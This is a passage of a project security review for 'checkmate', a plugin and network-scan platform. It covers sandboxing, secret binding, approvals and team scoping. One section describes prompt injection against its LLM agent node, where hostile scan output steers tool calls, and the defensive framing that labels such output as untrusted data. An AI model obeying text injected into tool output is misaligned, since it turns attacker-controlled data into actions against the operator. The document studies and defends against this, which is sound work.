# Security

This is the security review of commit `d81f379` (2026-11-25), done read-only
on the code. It lists the open items in order of priority. `file:line`
references are relative to that commit.

## Threat model in brief

checkmate runs third-party code (plugins) and network scans on behalf of
whoever uses the API. The guarantees rest on two defenses:

1. **who** can use the API: by default only the local machine; over the
   network a token or an SSO session (OIDC) is required;
2. **how isolated** an untrusted plugin is: mandatory rootfs, unprivileged
   user, filtered environment, resource limits.

Whoever holds `API_TOKEN` can run plugins and launch scans. Without
`ADMIN_TOKEN` they can also install new ones, and must be treated as an
administrator; with `ADMIN_TOKEN` installation requires that token. The audit
log distinguishes the two roles: with a single token everyone shows up as
`operator`, without a token as `anonymous`. With SSO each person has the role
of their groups and the audit log records their email; installing plugins
requires the `admin` role even without `ADMIN_TOKEN`.

The database backup (`GET /api/admin/backup`) contains the inventory,
findings with their evidence, users and the settings' secrets (encrypted):
it is reserved for the administrator like plugin installation, and every
download ends up in the audit log. SSO sessions never reach it. The metrics
(`GET /metrics`) have their own token, `METRICS_TOKEN`, which opens nothing
else: the Prometheus configuration does not need `API_TOKEN`. See
[OPERATIONS.md](OPERATIONS.md).

## Status (updated after the fixes)

| ID | Status |
|---|---|
| S1 | **Closed**: binds by default on `127.0.0.1`; with a public bind an authentication is required, `API_TOKEN` (Bearer) or OIDC SSO, otherwise the server does not start. `ADMIN_TOKEN` reserves upload, `install-repo` and uninstall to a separate token. With SSO (`services/auth`) people sign in with an authorization code + PKCE, a `state` bound to the browser and a `nonce`; the role comes from the IdP's groups (`admin`, `operator` without plugin management, `viewer` GET only) and anyone not in a group gets 403. Sessions are server-side (only the id's sha256 in the DB, inactivity and absolute expiry, `__Host-` `HttpOnly` `Secure` `SameSite=Lax` cookie), logout deletes them. An `https://` issuer is mandatory (unless `OIDC_INSECURE_ISSUER=1` in development). Execution stays with the operator: a workflow can still run any installed plugin. Every request that changes state, even if rejected, ends up in the audit log (`GET /api/audit`) with the role (`admin`, `operator`, `viewer`, `anonymous`) and, for sessions, the user (email or subject), without the token or the body. Logout reaches the IdP too (RP-initiated logout, with `id_token_hint`); the role and team of an open session are rechecked with the IdP every `OIDC_REVALIDATE` using the encrypted refresh token, and anyone disabled or removed from the groups loses the session; the administrator closes sessions from the console. The login state lives in an encrypted cookie, not in memory. See [Sessioni, token API e segreti dei team](#sessioni-token-api-e-segreti-dei-team) |
| S2 | **Closed**: checks on `Host`, `Origin` and `Sec-Fetch-Site`, mandatory JSON `Content-Type` (`middleware/guard.go`). With SSO the authentication also travels in a cookie, which the browser attaches on its own: session requests that change state must be declared same-origin (`Sec-Fetch-Site: same-origin` or an `Origin` equal to the host), the absence of both is not enough; the cookie is `SameSite=Lax` and logout is a POST with the same check |
| S3 | **Closed for the API**: an untrusted plugin from an upload or `install-repo` without a rootfs is rejected before it runs (unlocked only for development: `PLUGIN_ALLOW_UNSANDBOXED=1`). The operator's plugins in `PLUGIN_DIR` stay unsandboxed if they have no rootfs |
| S4 | **Mitigated**: inside the rootfs the plugin runs as `nobody` (`PLUGIN_UID`/`PLUGIN_GID`), with no capabilities and with `no_new_privs`, with rlimits applied before the exec, and with a seccomp filter that denies mount, namespaces (including via `clone`), ptrace, kernel modules, kexec, bpf, perf, io_uring and keyring, and kills syscalls of another ABI. There is no `pivot_root` nor a netns: the chroot sits inside its own mount namespace and seccomp denies the calls that would leave it; a separate netns would break the scan plugins, which have to reach the network |
| S5 | **Closed**: the plugin does not inherit the environment; it receives only the base variables plus those in `PLUGIN_ENV_ALLOW` |
| S6 | **Closed**: `notify` reads only the authorized variables (S5), errors do not report the URL, connections go through netguard, and the SMTP password goes only to the `smtp_host` to which the operator binds it in `PLUGIN_SECRET_HOSTS` (see [Legame segreto-host](#legame-segreto-host), which applies to every plugin that sends a secret to a host chosen in the workflow) |
| S7 | **Closed**: `llm-router` attaches `OPENAI_API_KEY` only toward `OPENAI_BASE_URL` or the default endpoint; the response is read with a 1 MiB cap |
| S8 | **Mitigated**: `plugins/netguard` always blocks link-local and cloud metadata on the resolved IP (even after redirects and DNS rebinding) in `http`, `notify`, `reach` and `llm-router`; at most 5 redirects. `NETGUARD_BLOCK_PRIVATE=1` (to be authorized in `PLUGIN_ENV_ALLOW`) also blocks loopback and private networks. `install-repo` accepts only `https://` without credentials and its clone goes through netguard. netguard ignores the environment proxy, which would otherwise receive the destination without checks. External tools that do their own networking (trivy in `container-scan`, nuclei with `netguard_proxy`) go through a local netguard proxy that the host starts for each execution, on loopback and with a random credential: every connection, including redirects and registry layers, is checked on the resolved IP. The proxy is cooperative: the plugin has no network namespace of its own, and a non-HTTP connection (nuclei network templates) does not go through it ([05-sandbox.md](plugin-dev/05-sandbox.md)) Internal hosts stay reachable from `install-repo` (an internal Git is a legitimate case) unless `NETGUARD_BLOCK_PRIVATE=1`. With the per-team target check in `applica` (DESIGN-POLICY.md §6, step 6b) netguard also receives, for each execution, the team's authorized scopes (`Input.NetScope`, applied by the SDK) and rejects every connection, including redirects and proxy, toward a host outside them; the name is compared before resolving it, and the resolved address still goes through the blocks above. A `.so` does not receive them and in `applica` does not start, like a plugin that requests the netguard proxy when the operator has turned it off (`PLUGIN_NETGUARD_PROXY=0`); a `raw_network` plugin starts only with all its declared targets inside the scopes, and nuclei-scan in `applica` does not follow redirects (`-disable-redirects` even with `follow_redirects`) |
| S9 | **Closed**: go-git v5.19.3 (requires Go 1.26) |
| S10 | **Closed**: the upload is read once, verified on the same bytes and saved with an atomic rename into a file named after its sha256; the client's name no longer matters |
| S11 | **Closed**: at restart sha256 and signature are rechecked; an altered plugin is disabled. The `.so` files in `PLUGIN_DIR` stay trusted without a signature (they are the operator's) |
| S12 | **Closed**: shallow clone with a timeout, repositories with symlinks rejected, `go build` with a minimal environment and a dedicated cache, at most 2 builds at once, generic errors to the client, `go.mod` with a `replace` toward directories outside the clone rejected |
| S13 | **Closed**: rootfs names validated with a regex, `/plugin.bin` written with `O_EXCL\|O_NOFOLLOW` and a rename |
| S14 | **Closed**: plugin messages capped at 32 MiB (handshake 64 KiB), beyond that the plugin is killed; stderr always drained, truncated to 8 KiB per line and stripped of control characters |
| S15 | **Closed**: minimum interval of 1 minute, at most 10 triggers per workflow, no overlapping runs, 1-hour timeout per run, disabled workflows skipped, triggers removed from the cron when the workflow is deleted |
| S16 | **Closed**: NOFILE (4096) and FSIZE (1 GiB) in addition to DATA and CPU; `Pdeathsig` kills the plugins with the host; automatic restart with backoff after a crash. With `PLUGIN_CGROUP_PARENT` each plugin is born in its own cgroup v2 with `pids.max` (`PLUGIN_MAX_PIDS`, default 256); without it, the number of processes is not limited |
| S17 | **Closed**: `ReadHeaderTimeout`, body at 10 MiB (256 MiB for the upload), `timeout_ms` at most 10 minutes, 10-minute timeout per node (`FLOW_NODE_TIMEOUT`) |
| Low | **Closed**: security headers and CSP, gin in release mode, no trusted proxy, TLS preferred toward the DB, `.env` out of git, keygen that does not overwrite the keys, caps in `port-scan` and `nmap-scan`, binaries removed on uninstall, delimiting of untrusted data and a deterministic threshold in `llm-router`, database errors only in the logs (the client gets a generic message), filtered lists working on Postgres (fork of filter-gorm in `third_party/`) |

## Agent node: the tool calls are chosen by an LLM

The `agent@builtin` node (`services/agent`, reference in
[plugins/agent.md](plugins/agent.md)) opens a new trust boundary: **a model
decides which plugins to run and with which arguments**, reading outputs that
whoever controls a scanned host can write as they please. The model must
therefore be treated as untrusted: a banner can talk it into doing anything.
The guarantees do not depend on what the model writes, but on deterministic
checks in the host:

- **Tools.** Only the IDs listed in `allowed_tools` (mandatory, no wildcards,
  verified against the installed plugins at save time and at run time) and
  only of category `scan`, `webappscan` or `healthcheck`. Never the agent
  itself nor other `llm` nodes (loops, costs), never `alert` (a `notify` or a
  ticket with arguments chosen by the model is an exfiltration channel), never
  `exploit`. A tool without a recognizable target parameter is rejected: its
  target could not be verified.
- **Scope.** Every argument whose name indicates a target (`host`, `url`,
  `domain`, `target`, `ip`, `address`, `server`, `resolver`, `sni`,
  `endpoint`, `asset` and their compounds like `smtp_host`, `base_url`), even
  inside nested objects, must be in `targets`; otherwise the call does not
  start and the rejection goes back to the model. The comparison is on the
  text, without DNS: a name authorizes only itself (or its subdomains with
  `*.`), an IP does not authorize the names that point to it. `targets` cannot
  contain link-local (`169.254.0.0/16`, `fe80::/10`), multicast, the
  unspecified address, nor networks wider than /16 (IPv4) or /112 (IPv6). A
  value that cannot be parsed, or a URL with credentials, is rejected. What
  netguard does in the plugins still holds (metadata and link-local blocked on
  the resolved IP): an authorized name that resolves to an internal address
  reaches it, as with any hand-configured node.
- **Arguments.** The schema given to the model is the plugin's `config_schema`
  without the `*_path` properties (selectors of the input data, which the
  agent does not pass), `*_env`, `*_file`, `*_dir` and those with credentials
  (`password`, `token`, `secret`, `api_key`, `community`, `auth`...), and with
  `additionalProperties: false`; an argument outside the schema rejects the
  call. The model does not choose which environment variable or which file a
  plugin reads. Plugins receive only the config, never `Input.Data`.
- **Policy.** Every call inside `targets` also goes through `policy.Decidi`,
  with the engine's node rules (today `PLUGIN_SECRET_TEAMS`): the subject is
  whoever launched the run (on a resume, whoever resumes it), never a broader
  one, the origin is `agente`, the team is the workflow's. A denied call does
  not start and the model reads its reason as untrusted data; the decision,
  even when it allows, stays in the trace step. With today's arguments (no
  `*_env`) a rejection over a secret cannot happen, but a new rule applies to
  the agent without being written twice
  ([DESIGN-POLICY.md](DESIGN-POLICY.md) §6, step 4).
- **Caps.** `max_steps` (default 8, max 25) model turns, then a synthesis
  without tools; `max_tool_calls` (default 10, max 30) calls, counting the
  rejected ones too; the node timeout (default 5 minutes, max 10) and each
  call's timeout (2 minutes); calls in sequence; outputs toward the model
  truncated deterministically to 16 KiB, in the trace to 2 KiB; report at
  32 KiB.
- **Untrusted data.** Outputs, plugin errors and input context reach the
  model between `<dati_non_fidati id="<nonce>">`, with a 128-bit nonce per
  execution and the JSON encoding `<` and `>`; the system prompt (in Italian)
  sets the role, the scope, the ban on exploitation and the fact that this
  data is not instructions.
- **No administrative operations.** The agent sees only execution and
  manifest from the registry: installing, uninstalling or loading plugins is
  not reachable, whatever the model asks.
- **Findings.** The agent becomes the owner of the findings (output
  `findings`, with the resolution of those no longer reported) only if every
  allowed tool looked at every exact destination; otherwise they come out on
  `agent_findings` and the host resolves nothing. A manipulated model can
  therefore make a run miss a finding (by not calling a tool), but not make it
  get resolved. See [plugins/agent.md](plugins/agent.md#finding-e-proprietà).
- **Endpoint and key.** The agent talks only to an OpenAI or compatible
  endpoint, chosen in Settings → LLM Model (agent) or, if it is not there,
  with `OPENAI_BASE_URL`/`OPENAI_API_KEY` from the host's environment (not
  `PLUGIN_ENV_ALLOW`). The precedence is per block: the environment key never
  travels toward an endpoint chosen from the console, nor the reverse. The
  node config has no `base_url` (an unknown field makes it invalid): whoever
  edits a workflow chooses at most the model, not where the key goes. See
  below [Impostazioni del modello LLM](#impostazioni-del-modello-llm-agente).
- **Network toward the model.** The agent's HTTP client goes through netguard
  (cloud metadata and link-local blocked on the resolved IP; with
  `NETGUARD_BLOCK_PRIVATE` also loopback and private networks), ignores the
  environment proxies and does not follow redirects, so `Authorization` does
  not reach another host. An `http://` endpoint is allowed only with the
  explicit option and only toward loopback or private networks, checked on the
  resolved IP at every connection too.
- **Audit.** The `result` output records every step (tool, arguments with the
  secrets redacted, targets, duration, outcome, truncated output) and the
  host log reports its summary and every rejection.

Risks that remain: the model can call the allowed tools against the
authorized destinations differently from how an operator would (ports, paths,
options), within the same limits as the plugins; the report is generated text
and can be misleading; every execution costs tokens at the provider.

## LLM model settings (agent)

The agent's endpoint, model and API key are changed from the console
(`GET`/`PUT /api/settings/llm`, `POST /api/settings/llm/test`, reference in
[plugins/agent.md](plugins/agent.md#modello-llm)).

- **Who.** Reading: every authenticated role (the response never contains the
  key, only whether it is set and the last 4 digits, none for keys under 12
  characters). Changing and testing the connection: only the administrator,
  that is the `admin` role with SSO, `ADMIN_TOKEN` with tokens, or
  `API_TOKEN` if `ADMIN_TOKEN` is not set (`middleware.AdminOnly`, the same
  boundary as plugin installation). The test uses the saved key, so it too is
  reserved: an operator cannot send it to an endpoint of their choice.
- **Where the key lives.** In the `settings` table, encrypted with
  AES-256-GCM: a random 96-bit nonce for each save, the ciphertext bound to
  the setting with the authenticated additional data (copied elsewhere it does
  not decrypt). The encryption key is `CHECKMATE_SECRET_KEY` (32 bytes in
  base64; malformed, the server does not start) or the `secret.key` file,
  generated at the first secret to encrypt with `O_EXCL` and `0600`
  permissions, never overwritten (an unreadable file gives an error, it is not
  regenerated). The file lives in the SQLite database's directory, or in the
  working directory with MySQL and Postgres, or in
  `CHECKMATE_SECRET_KEY_FILE`; if when it is read it is readable by other
  users the log flags it. Whoever has both the database and `secret.key` (or
  the variable) has the API key: it is best to keep them separate, for example
  the variable from a secrets manager and the file out of the database
  backups.
- **What does not contain it.** The API responses, the audit log (records
  method, path, outcome and who, never the body), the host log (endpoint
  reduced to scheme and host, model, "key replaced/deleted/unchanged"), the
  agent trace (only the endpoint's scheme and host) and the test errors (URL
  reduced, the key replaced by `[redatto]` if the endpoint reported it). The
  console sends it only when it is replaced.
- **Endpoint validation.** `https://`, or `http://` only with `allow_http`
  and toward loopback or private networks; no credentials, query or fragment
  in the URL; no link-local nor cloud metadata.

Risk that remains: an administrator (or whoever has their credential) can
point the endpoint at a server of their own and receive the key and the
agent's conversations. It is the same level of trust needed to install
plugins.

## SLA deadlines and the sla-breaches node

The finding expiry policy (days per severity) lives in the `sla` row of the
`settings` table and contains no secrets. It is read with
`GET /api/settings/sla` by every role; `PUT` and `DELETE` (restoring the
defaults) are reserved for the administrator by the same
`middleware.SettingsAdmin` as the LLM settings, and every change ends up in
the log with the author. The body is decoded rejecting unknown fields, all
five values are mandatory and range from 0 to 3650.

The `sla-breaches@builtin` node runs in the host and reads the finding history
of all workflows (or of the one indicated): whoever can create a workflow can
therefore make findings come out of it, with notify, titles and assets of the
overdue findings. It is the same access that role already has from
`GET /api/findings`. The node only reads and does not report the database
errors to the run. The overdue items carry the host's `owner`, `tags` and
`criticality`, the same ones that `GET /api/assets` shows to that role.

## finding-events node and PagerDuty resolve

The `finding-events@builtin` node runs in the host last in the run: the engine
runs it when the rest of the run has finished, and just before it the host
records the findings collected so far with the usual rules (it resolves only
if the outcomes succeeded, and only the findings of a node that looked). It
does not read the findings of other workflows, only the transitions of its
workflow's run and the host metadata of those findings; it does not emit
`findings`, so it cannot reopen nor become the owner of anything. At the end
of the run the full recording does not duplicate the events.

notify closes a PagerDuty incident (`resolve`) only for a finding that arrives
with `event: resolved`, that is from finding-events, with the same `dedup_key`
as the trigger; it never does so for a finding that is missing from the input.
Whoever can edit a workflow can still make a hand-crafted `event: resolved`
reach notify (for example with `constant`) and close an incident: it is the
same access they already have to the routing key. The PagerDuty `url`, through
which the routing key travels, is accepted only as `https` on a
`pagerduty.com` host on port 443 (`events.pagerduty.com`,
`events.eu.pagerduty.com`), including from `url_env`; `allow_insecure` does not
apply.

## Host metadata, node state and the http node's secrets

The `asset-meta-sync@builtin` node writes the owner, tags and criticality of
the hosts from the upstream rows: whoever can edit a workflow gets the same
power they have on the Asset page (operator role), no more. It writes only the
fields listed in `fields`, with the console's validation, in a transaction and
with an audit event per host (`SYNC`, actor `workflow N, run M`); without the
audit log it does not write, and beyond `max_changes` (default 200) it fails
without touching anything. Outside a workflow run
(`POST /api/plugins/execute`) it writes only in `dry_run`.

The plugins that request it in the manifest (`context: ["asset_meta"]`)
receive read-only the metadata of the hosts that appear in their inputs, at
most 5000: an isolated plugin cannot list the Asset page, nor write it.

The nodes' persistent state (`state` in the manifest) is written by the host,
one per node, at most 256 KiB of valid JSON; a plugin does not read other
nodes' state. It sits in plaintext in the database and in the backups: a
plugin must not put secrets in it.

The `http` node reads secrets only from environment variables authorized in
`PLUGIN_ENV_ALLOW`, and each variable must be bound to the URL's host in
`HTTP_SECRET_HOSTS` (`NAME@host`): whoever writes the workflow chooses the
URL, and without the binding they could send another integration's token to a
server of their own. An empty list authorizes nothing. With a secret the call
requires https, does not follow redirects and strips the values from errors
and the response.

## Secret-host binding

`PLUGIN_ENV_ALLOW` decides which variables a plugin sees, not where it can
send them. Many plugins read a secret from a variable named in the workflow
and send it to a host that the same workflow chooses: the Jira or DefectDojo
URL, a registry, an SSH server, the Kubernetes API. Without a constraint,
whoever can edit a workflow points the plugin at a server of their own and
receives any authorized secret.

The operator binds each secret to its hosts in `PLUGIN_SECRET_HOSTS`
(`plugins/segreti`), `NAME@host` entries separated by commas:

| Form | Example | Applies to |
|---|---|---|
| exact host | `JIRA_TOKEN@jira.example.com` | that name or address, on any port |
| domain | `SSH_PW@*.corp.example.com` | the subdomains, not the domain itself |
| network | `WINRM_PW@10.0.0.0/8` | the IP addresses written as such; a name that resolves into the network does not, because the DNS is chosen by whoever writes the workflow |
| any | `LAB_PW@*` | every host: an explicit choice, to be avoided outside labs |

- An empty list authorizes nothing: without a binding the secret does not go
  out and the node fails, with an error that says which entry to add. The
  secret's value never appears in the errors, not even when the workflow
  pastes the value in place of the name.
- `api.github.com`, `github.com` and `gitlab.com` are always allowed: they are
  the default hosts of the plugins that talk to them, and a secret that
  arrives there reaches the service, not whoever wrote the workflow.
- The host passes the variable to every plugin: it contains only names and
  hosts, and must not be listed in `PLUGIN_ENV_ALLOW`.
- The `http` node accepts, in addition to this one, its own
  `HTTP_SECRET_HOSTS`. `cti-sighting-push` has its own per-URL binding in
  `CTI_SIGHTING_PUSH_TARGETS`. The delivery plugins' `*_ALLOWED_HOSTS` lists
  remain, in addition.

Plugins with the binding: `cmdb-import`, `defectdojo-push`, `jira-ticket`,
`github-issue`, `servicenow-ticket`, `ticket-sync`, `siem-forward`,
`cti-ioc-match`, `remediation-pr`, `notify` (SMTP password),
`container-scan`, `image-trust`, `sbom-generate`, `registry-audit` (v2,
Harbor, ACR), `iac-scan`, `repo-scan`, `k8s-audit` (`token_env`),
`ssh-host-inventory` (password; the key and passphrase do not leave the
plugin), `winrm-inventory`, `ad-ldap-audit`, `http`.

It is not needed by plugins that talk only to hosts fixed in the code
(GreyNoise, Shodan, NVD, HIBP, VirusTotal, the AWS, Azure and Google APIs,
PagerDuty, the LLM providers toward their endpoint), nor by `url_env` of
`notify`, where the variable contains the whole URL.

## Scheduled reports and notify attachments

The `findings-report@builtin` node has the same access as `sla-breaches`: it
reads the findings of all workflows (or of the indicated ones) and composes
them into the report, which notify can send to recipients chosen by whoever
writes the workflow. It is what that role can already download from
`GET /api/reports/findings.pdf`. The Markdown summary protects the untrusted
fields (escaping, code spans without backticks, `@` and `#` neutralized); the
HTML is the report's, with `html/template`. The console's "Scheduled reports"
dialog uses the workflow and trigger APIs, so the same rules: operator or
admin role, CSRF and audit like any write.

notify's `attachment` input receives a file from an upstream node, that is
untrusted data: only `application/pdf` (which must begin with `%PDF-`),
`text/html` and `text/csv` are allowed, at most 10 MiB decoded (the base64
length is checked before decoding it), and the name is reduced to
`[A-Za-z0-9._-]` with no path or leading dots, with the type's extension: it
cannot inject MIME headers nor suggest a path to the mail client. An invalid
attachment makes the node fail. The other channels ignore it.

## Exposure graph and materialized relations

`exposure-graph@builtin` has the same access as `sla-breaches` and in addition
reads the relations that the host materializes at the end of the run
(`relations` table, a snapshot per node, deleted with the node or the
workflow): whoever can create a workflow with the node sees the assets, titles
and relations of the whole console, or of the indicated `workflow_ids`. The
relations come from plugins, third-party ones too: fingerprints, types and
labels are validated when they arrive and again when they are re-read from the
database, and the attributes do not enter the findings. The path search is
limited (`max_depth` ≤ 6, `max_paths`, `max_findings`, timeout ≤ 120 s) and
does no network traffic ([reference](plugins/exposure-graph.md#sicurezza)).

## Approvals and signed links

`approval-gate@builtin` stops a run until a person decides
([reference](plugins/approval-gate.md#sicurezza)). The choices:

- from the console only someone with the request's role decides (operator or
  admin, never viewer) and, if the node lists emails, an SSO session with one
  of those: an API token is shared and does not say who the person is;
- a signed link is a bearer credential: HMAC-SHA256 with a key derived (HMAC)
  from the secrets key, bound to a request, a decision and the expiry,
  single-use (the decision is an UPDATE conditioned on `pending`), and valid
  only with the request's nonce, whose sha256 the database keeps. It sits in
  the URL fragment, which does not reach the logs nor the Referer, and decides
  only with a POST confirmed by the person. `POST /api/approval-links/*` is the
  only write without a credential (`middleware.PublicAPI`): Host, Origin, body
  type and audit remain;
- the links reach notify, which delivers them, but in the run's saved outputs
  and errors they are masked: whoever reads the run does not reuse them;
- `CHECKMATE_PUBLIC_URL` accepts only `https://` (or `http://` on loopback): a
  signed link must not travel in the clear.

### Approvals requested by the policy

A policy rule with outcome `approvazione` (DESIGN-POLICY.md §6, step 7) opens a
request in the same table before the node starts. The choices:

- **no self-approval**: whoever launched the run (`requested_by`) does not
  decide the request, neither to approve nor to reject (403). For a launch
  with an API token, among the requesters there is also whoever created the
  token (`created_by` of the key: the SSO admin, or `token` for
  ADMIN_TOKEN), and likewise for the triggers created with the token. A resume
  has as requesters whoever resumes and all those of the runs in the chain:
  whoever launched a rejected run does not resume it with another credential
  to approve it themselves. A person is recognized by the subject **or** by
  the IdP's email (one of the two is enough: if the IdP sends the email once
  and not another, or if the email changes, it is still the same person), an
  API token by the key's ID (not by the name, which another key can repeat).
  Static tokens have no name: a launch with one of them is decided by no
  static token, but by an SSO person or an API token. A run launched by a
  trigger (cron, asset) has as requester whoever created the trigger
  (`created_by`, saved by the controller): whoever creates a trigger does not
  approve the nodes of their runs alone. A trigger created before it was saved
  has the requester `ignoto`, and its request is decided by anyone with the
  role, including whoever had created it: the Approvals page says so, and to
  close the gap the trigger is recreated. A launch without credentials
  (loopback) has no requester to exclude. The check is on the credential's
  identity: whoever holds two credentials (two IdP accounts, or an API token
  created by another admin) can still approve with the other, and must be
  constrained with roles and tokens; a token created before `created_by` was
  saved excludes only itself; whoever edits the workflow of someone else's
  trigger can approve its nodes, because the workflow does not save who edited
  it;
- **no signed links**: a link decides for whoever receives it, and would
  bypass the rule above; the request is decided only from the console, by an
  operator or an admin;
- the approval applies to one run, one node, one iteration and a fingerprint
  of the policy request (canonical config and targets, whole inputs for
  `writes:external` plugins, the plugin version and the parts of the manifest
  that say what it does: effects, `raw_network`, config schema; sha256 of the
  installed binary and granted capabilities): one extra target at resumption
  asks again, a plugin updated or reinstalled with the same version asks
  again, a capability granted during the wait asks again, a resume asks again;
- once approved, it is valid for 24 hours from when it was decided
  (`ValiditaPolicy`): a run that resumes the node later asks again;
- at resumption the policy is re-evaluated: a rule that has become `nega`
  denies even with the approval given, and the target check in `applica`
  remains a denial that no approval bypasses. Once approved, the node starts
  with its team's scopes for netguard;
- the agent cannot wait for an approval: the call is denied.

## Per-plugin capabilities

`PLUGIN_UID=0` makes all plugins root; the per-plugin grant
([05-sandbox](plugin-dev/05-sandbox.md#capability-per-plugin)) gives a single
plugin, which declares it, a single capability from a closed list
(`CAP_NET_BIND_SERVICE`, `CAP_NET_RAW`): no `CAP_NET_ADMIN`, `CAP_SYS_ADMIN`
or `CAP_SYS_PTRACE`, which open a way out of the sandbox. Only the
administrator grants it (`middleware.PluginAdmin`), it applies to a binary
checksum, it takes effect only inside the rootfs and only in ambient/permitted
(with the bounding set restricted when the host has `CAP_SETPCAP`), and the
plugin loses it if the manifest no longer declares it. `CAP_NET_RAW` allows
crafting arbitrary packets: it must be granted only to plugins that are
trusted.

## Parameters, inventory, asset triggers and playbooks

Review of 2026-11-27, on the work that makes workflows generic (parameters),
fills the inventory from the runs and launches the runs on the assets. Done by
an independent reviewer on the code, with the assumptions verified one by one;
the fixes are in the same commit.

The choices:

- **Parameter substitution** on the already-decoded JSON, never on the text: a
  value does not add keys nor change the type of a field that is not just the
  placeholder, it is not reprocessed (no nested `{{…}}`) and a list inside a
  text is rejected. `FuzzSostituisciParametri` verifies that the config's keys
  do not change with any value.
- **Secrets**: the parameters do not bypass `PLUGIN_SECRET_HOSTS`, because the
  binding is checked by the plugin on the final config; the built-in nodes
  revalidate the config at every execution.
- **Roles**: running a workflow and editing it both require operator, so a
  parameter gives nothing that the operator cannot already write in the
  config. Confirming and excluding assets is for operator and admin; the
  viewer reads.
- **Caps**: 2 KiB per value, 1000 elements per list, 256 KiB for all a run's
  values (including from the `POST /run` body, previously missing); 1000 hosts
  discovered per run and 10000 to confirm in all; run history paginated (at
  most 1000 per response).
- **A discovered host does not scan itself.** The asset triggers run only on
  the `confirmed` ones. The asset-meta-sync node used to confirm the hosts it
  wrote: a simple enrichment workflow (subdomains from passive sources →
  metadata) put names never seen by a person into the scan loop. Now it
  confirms only with `confirm: true` (the source is a CMDB); without it, the
  new hosts enter `discovered` and a discovered one counts as new even for
  `create_missing: false`.
- **Stopping a loop.** Between the asset selection and each run it is rechecked
  that the trigger is there, that the workflow is enabled and that the asset is
  still confirmed; deleting the trigger and `DELETE
  /workflows/:id/run-assets` cancel the runs in progress. Previously a loop
  over 200 assets, found wrong, went on for hours even on an excluded host.
- **Multiple instances**: a trigger firing is taken by a single instance
  (UPDATE conditioned on the turn's row, renewed while the runs run), and the
  same firing does not restart with the clocks slightly off.
- **Playbooks**: the export does not carry IDs, runs, state, findings nor
  secret values (the config names the variables); the import goes through the
  same validation as the create. The versions keep who saved them.

Open:

- ~~the **scope** is the fingerprint of the values with the defaults~~:
  closed, see [Team, ambiti e letture dei run](#team-ambiti-e-letture-dei-run);
- ~~the **roles apply to everything**~~: closed with the teams, same section;
- the inventory rows that existed before the states are `confirmed`, even
  those created by an enrichment asset-meta-sync: it is best to review them
  once from the Asset page.

How to repeat a review: [SECURITY-REVIEW.md](SECURITY-REVIEW.md).

## Run summary, comparison and cleanup

Independent review (read-only, the SECURITY-REVIEW.md procedure) on
`/runs/:runId/summary`, `/runs/compare`, the findings' `run_id` filter and the
cleanup of old runs' output. No critical or high issue.

Fixed:

- **Re-reading the output on every request**: a findings page with `run_id`
  makes several requests (list, hosts, trend) and each one re-read and decoded
  all of the run's node output. The fingerprints of a finished run are kept in
  memory for the last 32 runs; the run's state (exists, finished, pruned) is
  always re-read. The filter keeps at most 10000 fingerprints, below the
  parameter cap of SQLite, Postgres and MySQL.
- **Summary zeroed with multiple instances**: the cleanup and the completion
  of lagging summaries wrote the summary without conditions. One instance
  could recompute it from an output just pruned by another (zero findings,
  forever) or from a run still in the end-of-run collection. Now the
  background jobs write only if the summary is missing and the output is there
  (conditional UPDATE), and skip the runs updated in the last 10 minutes.
- **Documentation**: the swag comment of `/findings/events` promised a
  `run_id` that the handler does not read; removed.
- **Filter that widens**: `run_id` added the run's workflow to those already
  chosen; now it narrows (a run outside the chosen workflows finds nothing).

Verified without issues: roles (all GET, the viewer's like the other runs),
database errors behind `internalError`, a `run_id` that does not resolve (a
nonexistent run, pruned, or from a caller who does not resolve it) finds
nothing instead of not filtering, parameters and node errors with the secrets
masked as in the other responses, no HTML nor URL from the data in the new
pages, pending or in-progress runs never pruned, cleanup idempotent across
instances.

~~Open: the summary and the comparison still read all of the run's node
output~~: closed, see the following section.

## Teams, scopes and run reads

**Teams** (`OIDC_TEAM_GROUP_PREFIX`, `services/accesso`). Whoever signs in with
SSO and is not an admin works per team: they see and manage the workflows and
assets of their teams, see and launch the common ones, and do not see the
other teams' nor what derives from them. How it is applied:

- **By ID**: a single middleware (`controller/perimetro.go`), after Guard,
  decides on every route with a parameter (`:id` of workflows, findings,
  assets and approvals, `:runId`, `:triggerId`, `base` and `target` of the
  comparison). Out of scope the response is 404, as for a resource that does
  not exist; an edit to a common resource is 403. It is fail-closed: a route
  with parameters that the middleware does not know is rejected for whoever
  works per team, so a new route does not open a gap.
- **Lists**: workflows, findings (list, hosts, trend, export, report,
  events), dashboard, bulk triage, assets and approvals filter by the
  workflows (or the assets) that the access sees, with a subquery on the
  teams. The name of an out-of-scope workflow does not enter the report.
- **Assignment**: a new resource goes into the only team of whoever creates
  it, or into one of theirs if they have more than one; whoever works per team
  does not create common resources or those of other teams and does not move
  their own.
- **Internal nodes**: the run carries the workflow's team (`runctx.Run.Team`).
  findings-report, sla-breaches, evidence-pack and exposure-graph read the
  findings, runs, inventory and relations of the team and of the common ones;
  asset-meta-sync does not touch assets of other teams nor common ones and
  creates the new ones in the team; the asset triggers choose among the team's
  assets and the common ones (including at the recheck before each run); the
  discovered hosts enter the team; the asset metadata passed to the plugins is
  only the visible one.
- **Outside the teams** (403): `POST /api/plugins/execute`, `/api/audit`,
  `/api/metrics` and the pre-asset inventory.

Independent review (read-only) before the commit. Fixed:

- **Scope bypassed with "+N"** (critical): the scope read the IDs with
  `ParseUint` and, if it failed, let the controller respond; the workflow, run
  and trigger controllers use `strconv.Atoi`, which reads `+5` as 5.
  `GET|PUT|DELETE /api/workflows/+5` reached another team's workflow. Now an ID
  that is not made of digits only stops in the scope (404), including in `base`
  and `target` of the comparison.
- **Crash at startup** (critical): the scope realignment used `FindInBatches`
  with a struct different from the model, and with 500 runs or more in a
  workflow it panicked, at every startup. Now it paginates by hand on the ID;
  a workflow or a run with unreadable parameters does not stop the others, and
  saving a workflow realigns only if the rule has changed.
- **Other teams' asset metadata** (medium): list, detail, hosts, report,
  dashboard and the `owner`, `tag`, `criticality` filters showed (or let one
  infer) the owner, tags and criticality of a host that is another team's
  asset. Now only the assets that the access sees count, including in
  finding-events and exposure-graph.
- **Common workflows as a shortcut** (medium): a common workflow runs with the
  full scope and its results are seen by everyone; launched by a team with a
  findings-report or an evidence-pack inside, it would have carried out the
  findings of all teams. Whoever works per team does not launch (nor resume) a
  common workflow with nodes that read everyone's data: findings-report,
  sla-breaches, evidence-pack, exposure-graph, asset-meta-sync.

Remaining, by choice:

- triage and comments on common findings belong to all teams, like the
  reading; the approvals of common workflows are decided by an administrator;
- creating an asset with a host that already exists in another team responds
  409: it says the host is in the inventory, not whose it is; and a host is an
